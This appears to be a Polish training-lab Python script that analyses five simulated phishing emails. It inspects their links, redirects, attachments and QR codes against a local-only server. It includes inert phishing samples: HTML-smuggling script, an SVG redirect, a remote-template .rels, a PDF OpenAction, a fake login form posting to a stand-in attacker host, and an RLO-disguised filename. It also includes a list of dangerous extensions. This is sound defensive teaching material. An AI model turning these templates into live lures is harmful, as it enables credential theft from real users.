"""Lab 31/03: analiza linków, załączników i kodów QR z pięciu wiadomości — bez klikania.

Uruchomienie:  python -I ns31_03_phish_lab.py [--json]     (wymaga Javy w JAVA_HOME; pobiera com.google.zxing:core z Maven Central)
Próbki są nieszkodliwe i powstają w pamięci: zamiast złośliwego kodu zawierają tekst TEST. Serwer WWW działa tylko na 127.0.0.1.
"""
import base64, email, email.policy, hashlib, http.client, http.server, io, json, os, re, shutil, subprocess, sys, tempfile, threading, unicodedata, urllib.request, zipfile
from email.message import EmailMessage
from html.parser import HTMLParser
from pathlib import Path
from urllib.parse import parse_qs, unquote, urljoin, urlsplit

sys.stdout.reconfigure(encoding='utf-8')
LAB = Path(__file__).resolve().parent / 'ns31_03_linki_lab'
ZXING = 'https://repo1.maven.org/maven2/com/google/zxing/core/3.5.4/core-3.5.4.jar'
FIRMA = 'firma.example'


# ---------- próbki ----------
def zip_z(pliki, haslo=False):
    b = io.BytesIO()
    with zipfile.ZipFile(b, 'w') as z:
        for n, t in pliki:
            z.writestr(zipfile.ZipInfo(n, (2026, 12, 17, 8, 0, 0)), t)
    d = bytearray(b.getvalue())
    if haslo:                                   # ustaw bit „zaszyfrowany” w obu nagłówkach każdego pliku
        for sig, off in ((b'PK\x03\x04', 6), (b'PK\x01\x02', 8)):
            i = d.find(sig)
            while i >= 0:
                d[i + off] |= 1
                i = d.find(sig, i + 4)
    return bytes(d)


def office(dod):
    return zip_z([('[Content_Types].xml', '<Types/>'), ('word/document.xml', '<w:document/>'), *dod])


SMUG = '<html><body><h1>Dokument jest gotowy</h1><script>const d=atob("VEVTVA==");const u=URL.createObjectURL(new Blob([d]));const a=document.createElement("a");a.href=u;a.download="Umowa.iso";</script></body></html>'
PLIKI = [
    ('Raport.docx', office([])),
    ('Cennik.docm', office([('word/vbaProject.bin', b'\xd0\xcf\x11\xe0TEST')])),
    ('Oferta.docx', office([('word/_rels/settings.xml.rels', '<Relationships><Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://szablony.atak.example/s.dotm" TargetMode="External"/></Relationships>')])),
    ('Potwierdzenie.pdf', b'%PDF-1.7\n1 0 obj<</Type/Catalog/OpenAction 2 0 R>>endobj\n2 0 obj<</S/URI/URI(https://pliki.atak.example/p)>>endobj\n%%EOF'),
    ('Skan.pdf', b'MZ\x90\x00TEST'),
    ('Umowa.html', SMUG.encode()),
    ('Logo.svg', b'<svg xmlns="http://www.w3.org/2000/svg"><script>location="https://login.atak.example/"</script></svg>'),
    ('Faktura_2026.zip', zip_z([('Faktura_2026.pdf.js', 'TEST')], haslo=True)),
    ('Zdjecia.zip', zip_z([('wakacje\u202egnp.scr', 'TEST')])),
    ('Odsylacz.url', b'[InternetShortcut]\r\nURL=file://pliki.atak.example/udzial/x\r\n'),
]


def wiad(od, temat, html, zal=()):
    m = EmailMessage(policy=email.policy.SMTP)
    m['From'], m['To'], m['Subject'] = od, 'Anna <anna@firma.example>', temat
    m.set_content('Wersja HTML.')
    m.add_alternative(html, subtype='html')
    for n, d in zal:
        m.add_attachment(d, maintype='application', subtype='octet-stream', filename=n)
    return m.as_bytes()


# ---------- linki ----------
class Html(HTMLParser):
    def __init__(self):
        super().__init__()
        self.linki, self.formy, self.haslo, self.akt, self.tytul, self._t = [], [], False, None, '', False

    def handle_starttag(self, t, a):
        a = dict(a)
        if t == 'a' and a.get('href'):
            self.akt = [a['href'], '']
        if t == 'form':
            self.formy.append(a.get('action', ''))
        if t == 'input' and a.get('type') == 'password':
            self.haslo = True
        self._t = t == 'title'

    def handle_data(self, d):
        if self.akt:
            self.akt[1] += d
        if self._t:
            self.tytul += d

    def handle_endtag(self, t):
        if t == 'a' and self.akt:
            self.linki.append((self.akt[0], self.akt[1].strip()))
            self.akt = None
        if t == 'title':
            self._t = False


def parsuj(h):
    p = Html()
    p.feed(h)
    return p


def rozbroj(u):
    """hxxps://atak[.]example — zapis, którego program nie zamieni w link."""
    s = urlsplit(u)
    return u.replace(s.scheme + '://', s.scheme.replace('tt', 'xx') + '://', 1).replace(s.hostname or '\0', (s.hostname or '').replace('.', '[.]'), 1)


def ocen_url(u, tekst=''):
    uw = []
    s = urlsplit(u)
    h = (s.hostname or '').lower()
    if '@' in s.netloc:
        uw.append('nazwa przed @ to nie host')
    if FIRMA in h and not (h == FIRMA or h.endswith('.' + FIRMA)):
        uw.append('nasza nazwa w cudzym hoście')
    if 'xn--' in h:
        uni = h.encode().decode('idna')
        pisma = {unicodedata.name(c).split()[0] for c in uni if c.isalpha()}
        uw.append('punycode → %s (%s)' % (uni, ', '.join(sorted(pisma))))
    if any(v[0].startswith(('http://', 'https://')) for v in parse_qs(s.query).values()):
        uw.append('adres ukryty w parametrze')
    m = re.search(r'https?://([^/\s]+)', tekst)
    if m and m.group(1).lower() != h:
        uw.append('tekst pokazuje %s, link %s' % (m.group(1), h))
    if re.search('anna(@|%40)firma', unquote(u) + (base64.b64decode(s.fragment + '==').decode('latin1') if re.fullmatch(r'[A-Za-z0-9+/]{12,}', s.fragment) else '')):
        uw.append('zawiera adres odbiorcy')
    return h, uw


# ---------- serwer z przekierowaniami ----------
FORM = '<html><head><title>Poczta firma.example – logowanie</title></head><body><form action="https://zbieranie.atak.example/p"><input name="u"><input type="password" name="h"></form></body></html>'


class Www(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        h, p = self.headers['Host'], self.path
        cel = {('krotki.example', '/p7'): 'https://partner.example/wyjscie?u=https%3A%2F%2Fkurier-doplata.example%2Fstart',
               ('partner.example', '/wyjscie?u=https%3A%2F%2Fkurier-doplata.example%2Fstart'): 'https://kurier-doplata.example/start',
               ('klik.newsletter.example', '/c/881'): 'https://sklep.example/promocja'}.get((h, p))
        if cel:
            self.send_response(302)
            self.send_header('Location', cel)
            self.end_headers()
            return
        ua = self.headers.get('User-Agent', '')
        tresc = FORM if h == 'kurier-doplata.example' and 'Chrome/' in ua else '<html><title>404</title></html>' if h == 'kurier-doplata.example' else '<html><title>Promocja tygodnia</title></html>'
        self.send_response(404 if '404' in tresc else 200)
        self.end_headers()
        self.wfile.write(tresc.encode())

    def log_message(self, *a):
        pass


def pobierz(port, url, ua, limit=5):
    """Idzie za przekierowaniami bez JavaScriptu i ciasteczek. Nazwy prowadzą do serwera labu."""
    kroki = []
    for _ in range(limit):
        s = urlsplit(url)
        c = http.client.HTTPConnection('127.0.0.1', port, timeout=5)
        c.request('GET', (s.path or '/') + ('?' + s.query if s.query else ''), headers={'Host': s.hostname, 'User-Agent': ua})
        r = c.getresponse()
        tresc = r.read().decode()
        c.close()
        kroki.append([r.status, s.hostname])
        if r.status not in (301, 302, 303, 307, 308):
            p = parsuj(tresc)
            return {'kroki': kroki, 'haslo': p.haslo, 'form': p.formy, 'tytul': p.tytul}
        url = urljoin(url, r.getheader('Location'))
    raise RuntimeError('za dużo przekierowań')


# ---------- załączniki ----------
def typ(d):
    for sig, n in ((b'MZ', 'program Windows'), (b'%PDF-', 'PDF'), (b'PK\x03\x04', 'ZIP'), (b'\xd0\xcf\x11\xe0', 'stary Office'), (b'\x89PNG', 'PNG'), (b'[InternetShortcut]', 'skrót internetowy')):
        if d.startswith(sig):
            return n
    t = d[:200].lstrip().lower()
    return 'SVG' if t.startswith(b'<svg') else 'HTML' if t.startswith((b'<html', b'<!doctype html')) else 'nieznany'


OCZEK = {'pdf': 'PDF', 'zip': 'ZIP', 'html': 'HTML', 'svg': 'SVG', 'url': 'skrót internetowy', 'docx': 'ZIP', 'docm': 'ZIP'}
GROZNE = ('.js', '.scr', '.exe', '.vbs', '.lnk', '.hta', '.iso', '.bat', '.cmd', '.ps1', '.jar')


def ocen_plik(n, d):
    uw, t = [], typ(d)
    roz = n.rsplit('.', 1)[-1].lower()
    if OCZEK.get(roz) != t:
        uw.append('rozszerzenie .%s, zawartość: %s' % (roz, t))
    if t == 'ZIP':
        z = zipfile.ZipFile(io.BytesIO(d))
        for i in z.infolist():
            if i.flag_bits & 1:
                uw.append('zaszyfrowany ZIP')
            if '\u202e' in i.filename:
                uw.append('znak odwracający tekst w nazwie; prawdziwe rozszerzenie: ' + i.filename.rsplit('.', 1)[-1])
            elif i.filename.lower().endswith(GROZNE):
                uw.append('w środku: ' + i.filename)
            if i.filename.endswith('vbaProject.bin'):
                uw.append('makra VBA')
            if i.filename.endswith('.rels') and b'TargetMode="External"' in (r := z.read(i)):
                x = re.search(rb'Target="([^"]+)"', r).group(1).decode()
                if 'attachedTemplate' in r.decode():
                    uw.append('szablon z sieci: ' + urlsplit(x).hostname)
    if t == 'PDF':
        for k in (b'/OpenAction', b'/JavaScript', b'/Launch', b'/EmbeddedFile'):
            if k in d:
                uw.append('akcja ' + k.decode())
        uw += ['link: ' + urlsplit(x.decode()).hostname for x in re.findall(rb'/URI\(([^)]+)\)', d)]
    if t == 'HTML' and all(x in d for x in (b'atob(', b'new Blob', b'download')):
        uw.append('plik składany przez JavaScript (HTML smuggling)')
    if t == 'SVG' and b'<script' in d:
        uw.append('skrypt w obrazie SVG')
    if t == 'skrót internetowy':
        uw.append('odsyła do ' + re.search(rb'URL=(.+)', d).group(1).decode().strip())
    return {'nazwa': n, 'typ': t, 'sha256': hashlib.sha256(d).hexdigest(), 'uwagi': uw}


# ---------- Java: rozbiór adresów i QR ----------
ADRESY = ['https://firma.example/login', 'https://poczta.firma.example/', 'https://firma.example.atak.example/login', 'https://firma.example@atak.example/', 'https://atak.example/firma.example',
          'https://nie-firma.example/', 'https://atak.example/?u=https://firma.example/', 'http://firma.example/', 'https://xn--firm-83d.example/', 'https://atak.example\\@firma.example/']


def java(kat, *a):
    exe = Path(os.environ['JAVA_HOME']) / 'bin' / 'java'
    r = subprocess.run([str(exe), '-Dstdout.encoding=UTF-8', '-Djava.awt.headless=true', '-cp', str(kat / 'zxing.jar'), str(LAB / 'Linki.java'), *a], capture_output=True)
    if r.returncode:
        raise RuntimeError(r.stderr.decode('utf-8', 'replace'))
    return r.stdout.decode('utf-8').strip().splitlines()


def main():
    kat = Path(tempfile.mkdtemp(prefix='ns3103_', dir=os.environ.get('LAB_TMP')))
    srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Www)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        with urllib.request.urlopen(urllib.request.Request(ZXING, headers={'User-Agent': 'curl-lab'})) as r:
            (kat / 'zxing.jar').write_bytes(r.read())
        java(kat, 'qr-zapisz', 'https://mfa-firma.example/odnow#YW5uYUBmaXJtYS5leGFtcGxl', str(kat / 'qr.png'))
        (kat / 'url.txt').write_text('\n'.join(ADRESY), encoding='utf-8')
        hosty = [x.split('\t') for x in java(kat, 'hosty', str(kat / 'url.txt'))]
        WIAD = [
            ('1-paczka', wiad('Kurier <info@kurier-powiadomienia.example>', 'Dopłata do paczki', '<p>Śledź paczkę: <a href="https://krotki.example/p7">https://kurier.example/sledzenie</a></p>')),
            ('2-faktura', wiad('Księgowość <biuro@rachunki.example>', 'Faktura', '<p>Hasło do pliku: 2026</p>', [PLIKI[7]])),
            ('3-umowa', wiad('Kancelaria <umowy@kancelaria.example>', 'Umowa do podpisu', '<p>Otwórz załącznik w przeglądarce.</p>', [PLIKI[5]])),
            ('4-mfa', wiad('Dział IT <it@powiadomienia.example>', 'Odnów MFA', '<p>Zeskanuj kod telefonem.</p>', [('kod.png', (kat / 'qr.png').read_bytes())])),
            ('5-newsletter', wiad('Sklep <oferty@news.sklep.example>', 'Promocja', '<p><a href="https://klik.newsletter.example/c/881">https://sklep.example/promocja</a></p>')),
        ]
        wyn = {}
        BOT, PRZ = 'python-lab/1.0', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/144.0.0.0'
        for n, d in WIAD:
            m = email.message_from_bytes(d, policy=email.policy.default)
            w = {'linki': [], 'pliki': []}
            for u, t in parsuj(m.get_body(('html',)).get_content()).linki:
                h, uw = ocen_url(u, t)
                w['linki'].append({'url': rozbroj(u), 'uwagi': uw, 'bot': pobierz(srv.server_port, u, BOT), 'przegl': pobierz(srv.server_port, u, PRZ)})
            for z in m.iter_attachments():
                tr = z.get_payload(decode=True)
                o = ocen_plik(z.get_filename(), tr)
                if o['typ'] == 'PNG':
                    (kat / 'z.png').write_bytes(tr)
                    q = java(kat, 'qr-czytaj', str(kat / 'z.png'))[0]
                    o['uwagi'] = ['kod QR']
                    w['linki'].append({'url': rozbroj(q), 'uwagi': ocen_url(q)[1], 'qr': True})
                w['pliki'].append(o)
            wyn[n] = w
        W = {'wiadomosci': wyn, 'pliki': [ocen_plik(n, d) for n, d in PLIKI], 'hosty': hosty,
             'adresy': [[rozbroj(u), *ocen_url(u)] for u in ADRESY if '\\' not in u], 'idn': 'xn--firm-83d.example'.encode().decode('idna')}
        W['tekst_inny'] = [n for n, w in wyn.items() if any('tekst pokazuje' in x for l in w['linki'] for x in l['uwagi'])]
        W['haslo_bot'] = sum(l.get('bot', {}).get('haslo', False) for w in wyn.values() for l in w['linki'])
        W['haslo_przegl'] = sum(l.get('przegl', {}).get('haslo', False) for w in wyn.values() for l in w['linki'])
        print(json.dumps(W, ensure_ascii=False, indent=None if '--json' in sys.argv else 1))
    finally:
        srv.shutdown()
        srv.server_close()
        shutil.rmtree(kat, ignore_errors=True)


if __name__ == '__main__':
    main()
